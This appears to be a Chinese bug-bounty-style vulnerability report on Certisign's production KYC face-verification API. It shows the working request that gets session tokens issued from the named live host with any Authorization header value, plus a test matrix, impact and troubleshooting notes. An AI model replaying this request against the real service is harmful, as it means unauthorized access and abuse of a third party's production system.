# Certisign BioServices（FaceTec/Certibio）生产 KYC 会话 token 未授权签发

## 背景
- 版本指纹：`GET /api/v1/version` → `1.3.0`（FaceTec Sample/Certibio Server）
- 运行态：`GET /api/v1/status` + `Authorization: undefined` → `{"success":true,"running":true}`
- 调用方来自银行人脸采集前端 bundle 硬编码的 BaseURL / DeviceKeyIdentifier / PublicFaceScanEncryptionKey；
  其中 `Config.CredentialUser` 从未赋值，所以生产前端真实发送的就是 `Authorization: undefined`。

## 核心请求
```
GET /api/v1/session-token HTTP/1.1
Host: prod-core-api.bioservices.certisign.com.br
Authorization: undefined
User-Agent: <任意>

HTTP/1.1 200 OK
{"sessionToken":"<REDACTED>","success":true,
 "callData":{"path":"/session-token","clientIp":"<client-ip>"},
 "error":false,
 "notice":"You should only be reading this if you are in server-side code. Please make sure you do not allow the Certibio Server to be called from the public internet."}
```

## 对照矩阵
| Authorization | 结果 |
|---|---|
| `undefined` / `Bearer random123` / `Basic abc` / `zzz` / `Bearer a.b.c` | 200 + 新 sessionToken |
| 无该头 | 401 `{"status":"Unauthorized - Invalid Credential"}` |
| 仅 X-Device-Key，无 Authorization | 401 同上 |

→ 只校验头存在/非空，不校验内容。

## 处理端点边界（防止误报高危）
`POST /api/v1/match-3d-3d`、`POST /api/v1/idscan-only` 在 12+ 组
Authorization/body/UA（含有效 sessionId 与 RSA-PKCS1v15 封装的 faceScan）下恒 401：
`{"status":"Unauthorized - Invalid Credential"}`。
`/enrollment-3d`、`/process-request`、`/audit-trail`、`/images`、`/document` → 404/Next.js 壳。
说明本漏洞只到“签发 token”，未到“处理影像”。

## 影响
- 未授权调用生产 KYC 服务、批量签发会话 token（可耗配额/会话资源）；
- 可向生产 KYC 网关投放任意请求（噪声/滥用面）；
- 同包还明文硬编码 DeviceKeyIdentifier、BaseURL、PublicFaceScanEncryptionKey（2048-bit RSA），
  说明厂商要求“服务端调用”的接口被直接暴露给浏览器。

## 失败排查
| 现象 | 原因 |
|---|---|
| 401 即使带头 | 该部署启用了真实凭据校验 |
| 200 但 HTML | 打到了不同 vhost / 前端站点 |
| 处理端点也 200 | 升级为高危，需立即深入 |
| 连接异常 | 缺 --noproxy '*' 或 TLS 被中间盒改写 |